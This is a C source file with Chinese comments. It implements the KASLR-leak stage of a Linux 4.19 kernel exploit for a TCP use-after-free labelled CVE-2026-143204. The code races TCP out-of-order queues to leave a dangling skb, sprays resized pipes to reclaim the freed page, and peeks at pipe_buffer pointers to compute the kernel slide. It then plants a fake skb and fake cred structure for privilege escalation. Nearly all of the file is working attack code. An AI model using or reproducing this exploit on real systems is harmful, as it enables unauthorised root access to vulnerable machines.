/* leak.c — CVE-2026-143204 UAF 读路径：pipe_buffer.ops → KASLR
 *
 * 4.19 链（对应 V4bel/UAR full_run_leak_stage，并按 4.19 tcp_sendmsg
 * 与 SKB_FRAG_PAGE_ORDER 布局适配）：
 *   0. 竞态前在 aux pair 上先发 L(80,'L')：aux_rx 热滤波器把 L 丢弃（RET 0），
 *      L 的发送 skb 留在 aux_tx 的 tcp_rtx_queue（未 ACK）。
 *   1. race 造 victim 悬挂 ofo root（V 的 skb2 已被 child purge kfree，
 *      fclone 对象仍被 q 侧 skb1 引用）。
 *   2. close(q) abortive → 释放 q 写队列 → V 的 fclone 对象回 slab（同 CPU）。
 *   3. 独立 aux 线程（pin cpu_q）发 B(64,'B')：
 *        - aux_tx rtx_queue 非空 → first_skb=false → 线性区 0，B 的 64B
 *          载荷进 current->task_frag 的 order-3（32KB）page fragment，
 *          offset=0；
 *        - alloc_skb_fclone 复用 V 的 fclone 对象 → B 的 skb2 地址 = 悬挂指针。
 *   4. B 的载荷首字节 'B' 被滤波器放行；因 L 未到，B 是乱序包 →
 *      落 aux_rx 的 out_of_order_queue（rbnode 被写成合法单节点，
 *      rb_left/rb_right=NULL）而不是 receive_queue。
 *   5. connect(victim, AF_UNSPEC) → victim 的 stale ofo root 指向的正是
 *      B skb2；rb_first/rb_next/rb_erase 都在合法 rbnode 上完成 →
 *      kfree_skb(B skb2)（dataref 2→1，fclone_ref 2→1），不挂死。
 *   6. 建 384 条 pipe（默认 16 槽，先别 resize）；join aux 发送线程
 *      （线程退出时 release task_frag 对 order-3 page 的引用）。
 *   7. detach aux_rx 滤波器 → L 超时重传；aux_rx 收到 L 后 tcp_ofo_queue
 *      把悬挂的 B skb 移入 receive_queue，并累计 ACK L+B；
 *      发送侧释放 L/B 的 skb1：B 的 dataref 1→0 → 释放 B head 与
 *      order-3 page fragment（32KB 整块回 buddy）。aux_rx.receive_queue
 *      留下指向已释放 fclone 对象内 skb2 的悬挂项（B 载荷在 frag page
 *      offset 0..63）。
 *   8. consume L(80)；等 aux_tx unacked==0；把 384 条 pipe resize 到
 *      128KiB（bufs=32*40=1280B → kmalloc-2048，slab order=3=32KB，
 *      恰好匹配刚释放的 order-3 page）并写 8193B 填前 3 个 pipe_buffer。
 *      被释放的 32KB 块成为 kmalloc-2048 slab 页，offset 0 的 pipe_buffer
 *      数组即覆盖 B 载荷：words[0]=page, words[1]=off/len,
 *      words[2]=anon_pipe_buf_ops。
 *   9. MSG_PEEK aux_rx 读悬挂 B 的 64B → words[2] → KASLR slide。
 */
#include "uar.h"
#include "zyb419_syms.h"
#include <linux/filter.h>
#include <linux/sock_diag.h>
#include <poll.h>
#include <sys/resource.h>
#include <netinet/tcp.h>
#include <sched.h>
#include <stdatomic.h>
#include <stdbool.h>
#include <time.h>
#include <limits.h>

#ifndef IP_MINTTL
#define IP_MINTTL 21
#endif
#ifndef SO_DETACH_FILTER
#define SO_DETACH_FILTER 27
#endif
#ifndef SO_MEMINFO
#define SO_MEMINFO 55
#endif

#define LEAK_LOST_LEN       80U
#define LEAK_B_LEN          64U
#define LEAK_PIPE_COUNT     384U
/* 128KiB pipe ring → bufs=32*40=1280B → kmalloc-2048；4.19 SLUB
 * (nr_cpu_ids=4/8, min_objects=16) 下 kmalloc-2048 slab order=3 (32KB)，
 * 与 SKB_FRAG_PAGE_ORDER=get_order(32768)=3 的 page fragment 同阶。 */
#define LEAK_PIPE_BUFS      32U
#define LEAK_PIPE_SZ        (LEAK_PIPE_BUFS * 4096)   /* 131072 */
#define LEAK_PIPE_FILL      8193U  /* 填前 3 个 pipe_buffer（含 bufs[0].ops） */
#define LEAK_PEEK_LEN       64U

int  g_aux_tx = -1;
int  g_aux_rx = -1;
uint64_t g_kaslr_slide = 0;
uint64_t g_leak_pipe_page = 0;
int  g_leak_pipes_alive = 0;

static uint64_t now_ns(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec;
}

static uint64_t deadline_ms(unsigned ms)
{
    return now_ns() + (uint64_t)ms * 1000000ULL;
}

/* ---- aux pair：普通 TCP 连接对，rx 挂热滤波器 ---- */
int uar_make_aux_pair(const struct sock_filter *filter,
                      struct sockaddr_in *bound_out)
{
    struct sockaddr_in addr = {
        .sin_family = AF_INET,
        .sin_addr.s_addr = htonl(INADDR_LOOPBACK),
        .sin_port = 0,
    };
    int lfd, tx, rx, one = 1;
    socklen_t al = sizeof(addr);

    lfd = socket(AF_INET, SOCK_STREAM, 0);
    if (lfd < 0) {
        UAR_LOG("aux socket(lfd): %s", strerror(errno));
        return -errno;
    }
    setsockopt(lfd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
    if (bind(lfd, (struct sockaddr *)&addr, sizeof(addr)) != 0 ||
        listen(lfd, 1) != 0) {
        int e = errno;
        UAR_LOG("aux bind/listen: %s", strerror(e));
        close(lfd);
        return -e;
    }
    getsockname(lfd, (struct sockaddr *)&addr, &al);
    tx = socket(AF_INET, SOCK_STREAM, 0);
    if (tx < 0) {
        UAR_LOG("aux socket(tx): %s", strerror(errno));
        close(lfd);
        return -errno;
    }
    setsockopt(tx, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one));
    if (connect(tx, (struct sockaddr *)&addr, sizeof(addr)) != 0) {
        int e = errno;
        UAR_LOG("aux connect(tx): %s", strerror(e));
        close(lfd);
        close(tx);
        return -e;
    }
    rx = accept(lfd, NULL, NULL);
    close(lfd);
    if (rx < 0) {
        UAR_LOG("aux accept: %s", strerror(errno));
        close(tx);
        return -errno;
    }
    setsockopt(rx, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one));
    struct sock_fprog bpf = {
        .len = (unsigned short)g_filter_len, /* optmem_max 自适应长度 */
        .filter = (struct sock_filter *)filter,
    };
    if (setsockopt(rx, SOL_SOCKET, SO_ATTACH_FILTER, &bpf, sizeof(bpf)) != 0) {
        int e = errno;
        UAR_LOG("aux SO_ATTACH_FILTER: %s", strerror(e));
        close(tx);
        close(rx);
        return -e;
    }
    g_aux_tx = tx;
    g_aux_rx = rx;
    if (bound_out)
        *bound_out = addr;
    return 0;
}

static int send_once(int fd, const void *buf, size_t len)
{
    for (;;) {
        ssize_t n = send(fd, buf, len, MSG_DONTWAIT | MSG_NOSIGNAL);
        if (n == (ssize_t)len)
            return 0;
        if (n < 0 && (errno == EINTR || errno == EAGAIN)) {
            struct pollfd p = { .fd = fd, .events = POLLOUT };
            if (poll(&p, 1, 500) <= 0)
                return errno ? errno : ETIMEDOUT;
            continue;
        }
        return n < 0 ? errno : EIO;
    }
}

static int wait_queued(int fd, int want, unsigned timeout_ms, int *queued)
{
    uint64_t dl = deadline_ms(timeout_ms);
    for (;;) {
        int q = 0;
        if (ioctl(fd, FIONREAD, &q) != 0)
            return errno;
        if (q >= want) {
            *queued = q;
            return 0;
        }
        if (now_ns() >= dl)
            return ETIMEDOUT;
        struct pollfd p = { .fd = fd, .events = POLLIN };
        poll(&p, 1, 50);
    }
}

static int consume_exact(int fd, size_t length)
{
    unsigned char buf[LEAK_LOST_LEN];
    size_t off = 0;
    if (length > sizeof(buf))
        return EINVAL;
    while (off < length) {
        ssize_t n = recv(fd, buf + off, length - off, MSG_DONTWAIT);
        if (n > 0) {
            off += (size_t)n;
            continue;
        }
        if (n < 0 && errno == EINTR)
            continue;
        return n < 0 ? errno : ECONNRESET;
    }
    return 0;
}

static int read_rmem(int fd, unsigned *rmem)
{
    uint32_t mi[SK_MEMINFO_VARS];
    socklen_t l = sizeof(mi);
    memset(mi, 0, sizeof(mi));
    if (getsockopt(fd, SOL_SOCKET, SO_MEMINFO, mi, &l) != 0)
        return errno;
    *rmem = mi[SK_MEMINFO_RMEM_ALLOC];
    return 0;
}

/* 等 B 真正进入 aux_rx 接收侧记账（ofo，rmem_alloc>0） */
static int wait_rmem(int fd, unsigned timeout_ms, unsigned *rmem_out)
{
    uint64_t dl = deadline_ms(timeout_ms);
    unsigned last = 0;
    for (;;) {
        int e = read_rmem(fd, &last);
        if (e)
            return e;
        if (last > 0) {
            *rmem_out = last;
            return 0;
        }
        if (now_ns() >= dl) {
            *rmem_out = last;
            return ETIMEDOUT;
        }
        usleep(1000);
    }
}

static unsigned aux_tx_unacked(void)
{
    struct tcp_info ti;
    socklen_t l = sizeof(ti);
    if (g_aux_tx < 0)
        return 9999;
    memset(&ti, 0, sizeof(ti));
    if (getsockopt(g_aux_tx, IPPROTO_TCP, TCP_INFO, &ti, &l) != 0)
        return 9998;
    return ti.tcpi_unacked;
}

static int wait_all_acked(unsigned timeout_ms, unsigned *unacked_out)
{
    uint64_t dl = deadline_ms(timeout_ms);
    unsigned u = UINT_MAX;
    for (;;) {
        u = aux_tx_unacked();
        if (u == 0) {
            *unacked_out = u;
            return 0;
        }
        if (now_ns() >= dl) {
            *unacked_out = u;
            return ETIMEDOUT;
        }
        usleep(1000);
    }
}

/* ---- B 发送线程：独立 task_frag + 同 CPU 复用 V fclone 槽 ---- */
struct aux_send_arg {
    atomic_int ready;
    atomic_int go;
    atomic_int done;
    int err;
    int cpu;
};

static void *aux_send_thread(void *op)
{
    struct aux_send_arg *a = op;
    unsigned char behind[LEAK_B_LEN];

    uar_pin_cpu(a->cpu);
    memset(behind, 'B', sizeof(behind));
    atomic_store(&a->ready, 1);
    while (!atomic_load(&a->go))
        sched_yield();
    int e = send_once(g_aux_tx, behind, sizeof(behind));
    if (e)
        a->err = e;
    atomic_store(&a->done, 1);
    return NULL;
}

/* ---- pipe spray：bufs 数组（kmalloc-2048）重占 order-3 frag page ---- */
static int (*g_pipes)[2];
static unsigned g_pipes_made;

static int create_pipes_only(void)
{
    unsigned made = 0;
    g_pipes = calloc(LEAK_PIPE_COUNT, sizeof(*g_pipes));
    if (!g_pipes)
        return -1;
    for (unsigned i = 0; i < LEAK_PIPE_COUNT; i++) {
        g_pipes[i][0] = g_pipes[i][1] = -1;
        if (pipe(g_pipes[i]) != 0)
            break;
        /* 立即缩到 1 槽（40B → kmalloc-64）：默认 16 槽 bufs 是 kmalloc-1024，
         * 若留到后面 resize 时释放，会把 B head（kmalloc-1024）压在
         * freelist 底部，land 阶段 key spray 就打不中它。 */
        fcntl(g_pipes[i][1], F_SETPIPE_SZ, 4096);
        made++;
    }
    g_pipes_made = made;
    UAR_LOG("pipes precreated: made=%u", made);
    return made ? 0 : -1;
}

static int resize_and_fill_pipes(void)
{
    unsigned resized = 0, filled = 0;
    unsigned char one = 'Q';

    for (unsigned i = 0; i < g_pipes_made; i++) {
        if (fcntl(g_pipes[i][1], F_SETPIPE_SZ, LEAK_PIPE_SZ) != (int)LEAK_PIPE_SZ)
            continue;
        resized++;
    }
    /* 第一阶段只写 1B：populate bufs[0]（page/offset/len/ops）并保留
     * PIPE_BUF_FLAG_CAN_MERGE，使 leak 解除 KASLR 后能向同一数据页
     * 追加写入 slide 正确的 fake skb+cred（见 fill_fake_cred_into_pipes）。 */
    for (unsigned i = 0; i < g_pipes_made; i++) {
        if (write(g_pipes[i][1], &one, 1) == 1)
            filled++;
    }
    UAR_LOG("pipe spray: resized=%u buf0_ready=%u (1B/page, bufs=%u x %zuB → kmalloc-2048)",
            resized, filled, LEAK_PIPE_BUFS, (size_t)40);
    return filled ? 0 : -1;
}

/* 二段放置：leak 得到 slide 后，向每个 pipe 的数据页追加写入
 * （offset 1.. 合并到已有 buf[0]，CAN_MERGE），在页内 UAR_FAKE_PAGE_OFF
 * 处写入 slide 正确的 fake skb+cred。leak 拿到的 pipe_buffer[0].page
 * 对应其中任一 pipe，全部 pipe 写入保证它也被覆盖。 */
static int fill_fake_cred_into_pipes(uint64_t slide)
{
    enum { FAKE_TAIL = 256, TAIL_LEN = (int)UAR_FAKE_PAGE_OFF - 1 + FAKE_TAIL };
    unsigned char tail[TAIL_LEN];
    unsigned ok = 0;

    memset(tail, 'Q', sizeof(tail));
    uar_build_fake_cred(tail + (UAR_FAKE_PAGE_OFF - 1), slide);
    for (unsigned i = 0; i < g_pipes_made; i++) {
        if (g_pipes[i][1] < 0)
            continue;
        if (write(g_pipes[i][1], tail, sizeof(tail)) == (ssize_t)sizeof(tail))
            ok++;
    }
    UAR_LOG("fake cred 二段写入: %u pipes (page+%#x, tail=%zuB, slide=%#llx)",
            ok, UAR_FAKE_PAGE_OFF, sizeof(tail), (unsigned long long)slide);
    return ok ? 0 : -1;
}

static void retire_pipes(void)
{
    if (!g_pipes)
        return;
    for (unsigned i = 0; i < g_pipes_made; i++) {
        if (g_pipes[i][0] >= 0)
            close(g_pipes[i][0]);
        if (g_pipes[i][1] >= 0)
            close(g_pipes[i][1]);
    }
    free(g_pipes);
    g_pipes = NULL;
    g_pipes_made = 0;
}

void uar_leak_retire_pipes(void)
{
    if (g_leak_pipes_alive) {
        retire_pipes();
        g_leak_pipes_alive = 0;
    }
}

/* 扫 MSG_PEEK 载荷全部 qword，找 anon_pipe_buf_ops 运行时地址 */
static int scan_leak_payload(int fd, uint64_t *candidate)
{
    unsigned char data[LEAK_PEEK_LEN];
    ssize_t n;
    unsigned words;

    memset(data, 0, sizeof(data));
    errno = 0;
    n = recv(fd, data, sizeof(data), MSG_PEEK | MSG_DONTWAIT);
    if (n < 16) {
        int e = errno;
        int qn = -1;
        ioctl(fd, FIONREAD, &qn);
        UAR_LOG("scan: recv n=%zd errno=%d(%s) fionread=%d", n, e,
                strerror(e ? e : 0), qn);
        return e ? e : ENODATA;
    }
    words = (unsigned)(n / 8);
    {
        uint64_t w[8] = {0};
        for (unsigned k = 0; k < 8 && k < words; k++)
            memcpy(&w[k], data + k * 8, 8);
        memcpy(&g_leak_pipe_page, data, 8); /* pipe_buffer[0].page */
        UAR_LOG("peek n=%zd words[0..7]=%#llx %#llx %#llx %#llx %#llx %#llx %#llx %#llx",
                n,
                (unsigned long long)w[0], (unsigned long long)w[1],
                (unsigned long long)w[2], (unsigned long long)w[3],
                (unsigned long long)w[4], (unsigned long long)w[5],
                (unsigned long long)w[6], (unsigned long long)w[7]);
    }
    for (unsigned i = 0; i < words; i++) {
        uint64_t p;
        memcpy(&p, data + i * 8, 8);
        if ((p >> 48) != 0xffff)
            continue;
        uint64_t base = UAR_SYM_ANON_PIPE_BUF_OPS;
        if (p < base)
            continue;
        uint64_t disp = p - base;
        if (disp < UAR_KASLR_MAX && (disp & (UAR_KASLR_ALIGN - 1)) == 0) {
            *candidate = p;
            UAR_LOG("leak hit: words[%u]=0x%llx → slide=0x%llx",
                    i, (unsigned long long)p, (unsigned long long)disp);
            return 0;
        }
    }
    uint64_t first;
    memcpy(&first, data, 8);
    UAR_LOG("leak miss: n=%zd first=0x%llx", n, (unsigned long long)first);
    return ENOENT;
}

int uar_leak_kaslr(void)
{
    struct linger abortive = { .l_onoff = 1, .l_linger = 0 };
    struct aux_send_arg sa;
    pthread_t th;
    int queued = 0, err;
    unsigned rmem = 0, unacked = 0;
    uint64_t candidate = 0;

    UAR_LOG("leak 阶段开始（race 悬挂态需已就绪）");
    uar_pin_cpu(g_race_q_cpu);
    if (g_victim_fd < 0 || g_aux_rx < 0 || g_aux_tx < 0) {
        UAR_LOG("前置未就绪（victim=%d aux_tx=%d aux_rx=%d）",
                g_victim_fd, g_aux_tx, g_aux_rx);
        return -1;
    }

    memset(&sa, 0, sizeof(sa));
    sa.cpu = g_race_q_cpu;
    if (pthread_create(&th, NULL, aux_send_thread, &sa) != 0) {
        UAR_LOG("aux 发送线程创建失败");
        return -1;
    }
    while (!atomic_load(&sa.ready))
        sched_yield();

    /* q abortive close：释放 q 写队列（L/V skb1）→ V 的 fclone 回 slab */
    if (g_q_fd >= 0) {
        setsockopt(g_q_fd, SOL_SOCKET, SO_LINGER, &abortive, sizeof(abortive));
        close(g_q_fd);
        g_q_fd = -1;
    }

    /* 同 CPU 发 B：fclone 复用 V 槽；B 载荷进 aux 线程 task_frag 的
     * order-3 page offset 0 */
    atomic_store(&sa.go, 1);
    while (!atomic_load(&sa.done))
        sched_yield();
    if (sa.err)
        UAR_LOG("B 发送失败: %s", strerror(sa.err));
    pthread_join(th, NULL); /* 线程退出 → task_frag put_page(order-3) */

    /* B 应作为乱序包进入 aux_rx 的 ofo（rmem_alloc>0，FIONREAD 仍 0） */
    err = wait_rmem(g_aux_rx, 1500, &rmem);
    ioctl(g_aux_rx, FIONREAD, &queued);
    UAR_LOG("B/OOO 状态: rmem=%u fionread=%d aux_tx.unacked=%u (wait=%d)",
            rmem, queued, aux_tx_unacked(), err);

    /* natural stale purge：victim 悬挂 ofo root = B skb2（rbnode 合法） */
    {
        struct sockaddr unspec = { .sa_family = AF_UNSPEC };
        if (connect(g_victim_fd, &unspec, sizeof(unspec)) != 0)
            UAR_LOG("stale purge connect: %s（继续）", strerror(errno));
    }
    UAR_LOG("stale purge 完成（B skb2 已释放，aux_rx.ofo 仍悬挂引用）");

    /* 先建 pipe（默认 16 槽 = kmalloc-1024，早于 B head 释放） */
    if (create_pipes_only() < 0) {
        UAR_LOG("pipe 预创建失败");
        return -1;
    }

    /* detach 滤波器 → L 超时重传进接收队列，tcp_ofo_queue 把悬挂 B
     * 移到 receive_queue 并累计 ACK */
    {
        int zero = 0;
        if (setsockopt(g_aux_rx, SOL_SOCKET, SO_DETACH_FILTER, &zero,
                       sizeof(zero)) != 0)
            UAR_LOG("detach filter: %s", strerror(errno));
    }
    err = wait_queued(g_aux_rx, (int)(LEAK_LOST_LEN + LEAK_B_LEN), 6000,
                      &queued);
    UAR_LOG("L 重传入队: queued=%d wait=%d unacked=%u", queued, err,
            aux_tx_unacked());
    if (err) {
        UAR_LOG("等待 L 重传失败");
        retire_pipes();
        return -1;
    }

    /* RST shield（沿用上游） */
    {
        int ttl = 200;
        setsockopt(g_aux_rx, IPPROTO_IP, IP_MINTTL, &ttl, sizeof(ttl));
    }

    /* 消费 L(80)，把读位置推进到 B */
    err = consume_exact(g_aux_rx, LEAK_LOST_LEN);
    if (err) {
        UAR_LOG("consume L 失败: %d", err);
        retire_pipes();
        return -1;
    }

    /* 等 L/B 累计 ACK：B skb1 释放 → dataref 1→0 → B 的 order-3
     * page fragment 整块回 buddy */
    err = wait_all_acked(3000, &unacked);
    UAR_LOG("累计 ACK 等待: unacked=%u wait=%d", unacked, err);
    if (err) {
        UAR_LOG("等待 ACK 失败");
        retire_pipes();
        return -1;
    }

    /* resize 到 128KiB（kmalloc-2048, order-3 slab）并写 8193B 填 bufs */
    if (resize_and_fill_pipes() < 0) {
        UAR_LOG("pipe resize/fill 失败");
        retire_pipes();
        return -1;
    }

    /* MSG_PEEK 读悬挂 B：frag page offset 0 → pipe_buffer[0].ops。
     * 成功后不 retire pipes：fake cred 寄居在 pipe 数据页（UAR_FAKE_PAGE_OFF）。 */
    err = scan_leak_payload(g_aux_rx, &candidate);
    if (err) {
        retire_pipes();
        UAR_LOG("MSG_PEEK 扫描失败: %d", err);
        return -1;
    }
    g_kaslr_slide = candidate - UAR_SYM_ANON_PIPE_BUF_OPS;
    if (fill_fake_cred_into_pipes(g_kaslr_slide) < 0) {
        retire_pipes();
        UAR_LOG("fake cred 二段写入失败");
        return -1;
    }
    g_leak_pipes_alive = 1;
    g_state.kimage_text_base = UAR_IMAGE_BASE + g_kaslr_slide;
    g_state.sock_def_readable = candidate;
    g_state.stage = 2;
    UAR_LOG("KASLR 解除: slide=0x%llx image=0x%llx",
            (unsigned long long)g_kaslr_slide,
            (unsigned long long)g_state.kimage_text_base);
    return 0;
}
